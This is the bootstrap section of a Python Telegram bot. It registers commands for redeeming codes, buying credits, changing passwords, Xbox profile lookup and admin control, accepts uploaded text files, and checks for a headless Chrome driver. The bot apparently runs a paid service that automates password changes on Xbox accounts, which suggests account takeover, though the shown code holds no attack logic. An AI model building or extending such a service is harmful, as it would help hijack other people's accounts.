async def post_init(app):
    app.bot_data["sweeper"] = asyncio.create_task(sweeper(app))
    app.bot_data["health"] = await health_server()
    await app.bot.set_my_commands([
        BotCommand("start", "Home"),
        BotCommand("redeemcode", "Activate a code"),
        BotCommand("process", "Change a password"),
        BotCommand("xbox", "Xbox profile lookup"),
        BotCommand("cancel", "Abort running job"),
        BotCommand("status", "Job status"),
        BotCommand("stats", "Statistics"),
        BotCommand("credits", "Credit balance"),
        BotCommand("help", "Commands"),
        BotCommand("panel", "Admin panel"),
    ])
    print(f"Bot online — owner {DEV_OWNER}")


async def post_shutdown(app):
    task = app.bot_data.get("sweeper")
    if task:
        task.cancel()
    runner = app.bot_data.get("health")
    if runner:
        await runner.cleanup()
    for uid in list(store.sessions):
        await _cleanup(uid)


# ---------------------------------------------------------------- bootstrap
def resolve_token():
    for key in ("TELEGRAM_TOKEN", "BOT_TOKEN", "TG_TOKEN", "TOKEN"):
        val = (os.environ.get(key) or "").strip()
        if val:
            return val
    return (store.config.get("telegram_token") or "").strip() or None


def preflight():
    for label, path in (("CHROME_BIN", CHROME_BIN), ("CHROMEDRIVER_PATH", CHROMEDRIVER_PATH)):
        if os.path.exists(path):
            try:
                out = subprocess.run([path, "--version"], capture_output=True, text=True, timeout=20)
                print(f"[preflight] {label} ok: {(out.stdout or out.stderr).strip()}")
            except Exception as exc:
                print(f"[preflight] {label} present but failed --version: {exc}")
        else:
            print(f"[preflight] {label} MISSING at {path}")
    print(f"[preflight] DATA_DIR={DATA_DIR} writable={os.access(DATA_DIR, os.W_OK)}")
    print(f"[preflight] SE_OFFLINE={os.environ.get('SE_OFFLINE')}")


def main():
    preflight()
    token = resolve_token()
    if not token:
        print(
            "TELEGRAM_TOKEN not found.\n"
            f"Set it in Render → Environment, or add \"telegram_token\" to {CONFIG_FILE}\n"
        )
        raise SystemExit(1)

    request = HTTPXRequest(
        connect_timeout=60, read_timeout=60, write_timeout=60, pool_timeout=60,
        httpx_kwargs={"trust_env": False},
    )
    app = (
        ApplicationBuilder().token(token).request(request)
        .concurrent_updates(True).post_init(post_init).post_shutdown(post_shutdown).build()
    )

    for name, fn in {
        "netcheck": netcheck_handler,
        "start": start_handler, "help": help_handler, "redeemcode": redeem_handler,
        "process": process_handler, "xbox": xbox_handler, "cancel": cancel_handler,
        "status": status_handler, "stats": stats_handler, "credits": credits_handler,
        "panel": panel_handler, "gencode": gencode_handler, "codes": codes_handler,
        "expirecode": expirecode_handler, "auth": auth_handler, "unauth": unauth_handler,
        "users": users_handler, "addcredits": addcredits_handler, "ban": ban_handler,
        "unban": unban_handler, "banned": banned_handler, "audit": audit_handler,
        "broadcast": broadcast_handler, "set_webhook": set_webhook_handler,
        "drivercheck": drivercheck_handler,
    }.items():
        app.add_handler(CommandHandler(name, fn))

    app.add_handler(CallbackQueryHandler(callback_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_handler))
    app.add_handler(MessageHandler(filters.Document.TXT, document_handler))
    app.add_handler(MessageHandler(filters.Document.MimeType("text/plain"), document_handler))

    print("Polling…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
